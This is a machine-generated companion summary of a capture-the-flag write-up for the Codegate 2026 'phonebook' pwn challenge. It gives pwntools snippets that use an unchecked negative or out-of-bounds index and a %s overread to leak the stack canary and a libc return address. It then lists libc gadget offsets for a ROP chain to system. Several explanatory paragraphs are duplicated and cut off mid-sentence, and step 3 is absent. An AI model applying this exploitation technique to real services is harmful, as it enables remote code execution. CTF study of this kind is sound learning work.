# pwn/phonebook

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2FE4470F70A19469`
> Repository: CloudTronUSA/codegate2026-writeups
> Original path: pwn/phonebook.md
> Source: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/pwn/phonebook.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge gives a small phonebook program over TCP. The core bug is that every phonebook action trusts the user-supplied index, including negative and out-of-bounds values. The records live on main's stack, so an out-of-bounds index lets us read and write data around main's stack frame. The final working path is: 1. use list to overread from record 7 into out-of-bounds record 8 2. leak the canary 3. leak the libc return address 4. compute libc base 5. overwrite main's saved return address with a stack ROP chain 6. exit the program so main returns into our chain 7. run cat /home/ctf/flag

## Concept

This challenge gives a small phonebook program over TCP. The core bug is that every phonebook action trusts the user-supplied index, including negative and out-of-bounds values. The records live on main's stack, so an out-of-bounds index lets us read and write data around main's stack frame. The final working path is: 1. use list to overread from record 7 into out-of-bounds record 8 2. leak the canary 3. leak the libc return address 4. compute libc base 5. overwrite main's saved return address with a stack ROP chain 6. exit the program so main returns into our chain 7. run cat /home/ctf/flag

## Objective

Reproduce the documented solution for pwn/phonebook and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Reverse the binary layout
- 1. Reverse the binary layout (command 2)
- 1. Reverse the binary layout (command 3)
- 2. Identify the interesting out-of-bounds index

## Tools

python, pwntools, strings

## Phases

### analysis: 1. Reverse the binary layout

Disassembling main, create, edit, and list shows the stack layout. main allocates the whole phonebook on its stack: So the phonebook base is: Each entry is 0x60 bytes: This comes from the repeated pattern in create and edit: and then: The key bug: there is no bounds check on idx. That means an index like 8 or -1 accesses memory outside the 8 valid entries.

```asm
sub rsp, 0x320
lea rax, [rbp-0x310]
```

**Expected:** book = rbp - 0x310

### analysis: 1. Reverse the binary layout (command 2)

Disassembling main, create, edit, and list shows the stack layout. main allocates the whole phonebook on its stack: So the phonebook base is: Each entry is 0x60 bytes: This comes from the repeated pattern in create and edit: and then: The key bug: there is no bounds check on idx. That means an index like 8 or -1 accesses memory outside the 8 valid entries.

```c
entry = book + idx * 0x60
phone    = entry + 0x00
lastName = entry + 0x20
firstName= entry + 0x40
```

**Expected:** book = rbp - 0x310

### analysis: 1. Reverse the binary layout (command 3)

Disassembling main, create, edit, and list shows the stack layout. main allocates the whole phonebook on its stack: So the phonebook base is: Each entry is 0x60 bytes: This comes from the repeated pattern in create and edit: and then: The key bug: there is no bounds check on idx. That means an index like 8 or -1 accesses memory outside the 8 valid entries.

```asm
rax = idx
rax = rax*3
shl rax, 5        ; idx * 0x60
add rax, book
```

**Expected:** book = rbp - 0x310

### analysis: 2. Identify the interesting out-of-bounds index

For idx = 8: So record 8 lands directly on top of main's epilogue data: Breaking down entry8.phone: This is the index used for the final exploit, because it lets us rewrite: 1. the canary 2. saved rbp 3. saved return address 4. the next stack words used by a ROP chain

**Expected:** entry8 = (rbp - 0x310) + 8*0x60 = rbp - 0x10
...
entry8.phone    = rbp-0x10 .. rbp+0x0f
entry8.lastName = rbp+0x10 .. rbp+0x2f
entry8.firstName= rbp+0x30 .. rbp+0x4f
...
rbp-0x10 .. rbp-0x09   padding/gap
rbp-0x08 .. rbp-0x01   stack canary
rbp+0x00 .. rbp+0x07   saved rbp
rbp+0x08 .. rbp+0x0f   saved return address

### analysis: 4. Understand why `list` leaks memory

list only iterates indexes 0..7, but it prints strings using %s: It only checks: It does not check whether the strings are actually terminated inside the record. That means if we fill record[7].firstName with 32 non-zero bytes, printf("%s") keeps reading past the end of record 7 into whatever comes next on the stack. What comes next is exactly the out-of-bounds record 8. So list becomes our read primitive.

```asm
printf("[%d] %s %s / %s", idx, firstName, lastName, phone)
```

### analysis: 4. Understand why `list` leaks memory (command 2)

list only iterates indexes 0..7, but it prints strings using %s: It only checks: It does not check whether the strings are actually terminated inside the record. That means if we fill record[7].firstName with 32 non-zero bytes, printf("%s") keeps reading past the end of record 7 into whatever comes next on the stack. What comes next is exactly the out-of-bounds record 8. So list becomes our read primitive.

```asm
if (firstName[0] != 0)
```

### analysis: 5. Leak the canary

First create record 7 with a fully non-zero firstName: Then write 9 non-zero bytes into record[8].phone: Why 9 bytes? Because record 8 starts at rbp-0x10, so the first 8 bytes are just the gap before the canary. The 9th byte reaches the first canary byte. But the real canary starts with 0x00, which would stop %s. By writing one non-zero byte there, list continues printing across the canary region. Then call list and parse the first printed line: Why prepend b"\x00"? Because the true canary alway

```python
create_entry(p, 7, b"F" * 32)
```

**Expected:** 00 + leaked_bytes_1_to_7

### analysis: 5. Leak the canary (command 2)

First create record 7 with a fully non-zero firstName: Then write 9 non-zero bytes into record[8].phone: Why 9 bytes? Because record 8 starts at rbp-0x10, so the first 8 bytes are just the gap before the canary. The 9th byte reaches the first canary byte. But the real canary starts with 0x00, which would stop %s. By writing one non-zero byte there, list continues printing across the canary region. Then call list and parse the first printed line: Why prepend b"\x00"? Because the true canary alway

```python
edit8_phone_only(p, b"G" * 9)
```

**Expected:** 00 + leaked_bytes_1_to_7

### analysis: 5. Leak the canary (command 3)

First create record 7 with a fully non-zero firstName: Then write 9 non-zero bytes into record[8].phone: Why 9 bytes? Because record 8 starts at rbp-0x10, so the first 8 bytes are just the gap before the canary. The 9th byte reaches the first canary byte. But the real canary starts with 0x00, which would stop %s. By writing one non-zero byte there, list continues printing across the canary region. Then call list and parse the first printed line: Why prepend b"\x00"? Because the true canary alway

```python
marker = b"F" * 32 + b"G" * 9
idx = line.index(marker) + len(marker)
canary = b"\x00" + line[idx:].split(b"  / ")[0][:7]
```

**Expected:** 00 + leaked_bytes_1_to_7

### analysis: 6. Leak libc from the saved return address

Now we want the saved return address from main, which sits right after saved rbp. To make printf continue far enough, we overwrite record[8].phone with: This does three things: 1. b"H"*8 fills the gap 2. b"I" + canary[1:] makes the canary bytes printable while preserving bytes 1..7 3. b"J"*8 makes saved rbp non-zero, so %s keeps going into the return address Then another list leaks the return address: Only 6 bytes are needed because user-space pointers on x86-64 have the top 2 bytes zero. The le

```python
payload = b"H" * 8 + b"I" + canary[1:] + b"J" * 8
```

**Expected:** 0x2a1ca
...
RET      = 0x2882f
POP_RDI  = 0x10f75b
BINSH    = 0x1cb42f
SYSTEM   = 0x58740
EXIT     = 0x47b90

### analysis: 6. Leak libc from the saved return address (command 2)

Now we want the saved return address from main, which sits right after saved rbp. To make printf continue far enough, we overwrite record[8].phone with: This does three things: 1. b"H"*8 fills the gap 2. b"I" + canary[1:] makes the canary bytes printable while preserving bytes 1..7 3. b"J"*8 makes saved rbp non-zero, so %s keeps going into the return address Then another list leaks the return address: Only 6 bytes are needed because user-space pointers on x86-64 have the top 2 bytes zero. The le

```python
marker = b"F" * 32 + payload
idx = line.index(marker) + len(marker)
ret_leak = line[idx:].split(b"  / ")[0][:6]
ret_addr = u64(ret_leak.ljust(8, b"\x00"))
```

**Expected:** 0x2a1ca
...
RET      = 0x2882f
POP_RDI  = 0x10f75b
BINSH    = 0x1cb42f
SYSTEM   = 0x58740
EXIT     = 0x47b90

### analysis: 6. Leak libc from the saved return address (command 3)

Now we want the saved return address from main, which sits right after saved rbp. To make printf continue far enough, we overwrite record[8].phone with: This does three things: 1. b"H"*8 fills the gap 2. b"I" + canary[1:] makes the canary bytes printable while preserving bytes 1..7 3. b"J"*8 makes saved rbp non-zero, so %s keeps going into the return address Then another list leaks the return address: Only 6 bytes are needed because user-space pointers on x86-64 have the top 2 bytes zero. The le

```python
libc_base = ret_addr - 0x2A1CA
```

**Expected:** 0x2a1ca
...
RET      = 0x2882f
POP_RDI  = 0x10f75b
BINSH    = 0x1cb42f
SYSTEM   = 0x58740
EXIT     = 0x47b90

## Source

- Repository: `CloudTronUSA/codegate2026-writeups`
- Path: `pwn/phonebook.md`
- Commit: `03a808133c21b217d4b56d02616ff70ae5d966ab`
- URL: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/pwn/phonebook.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
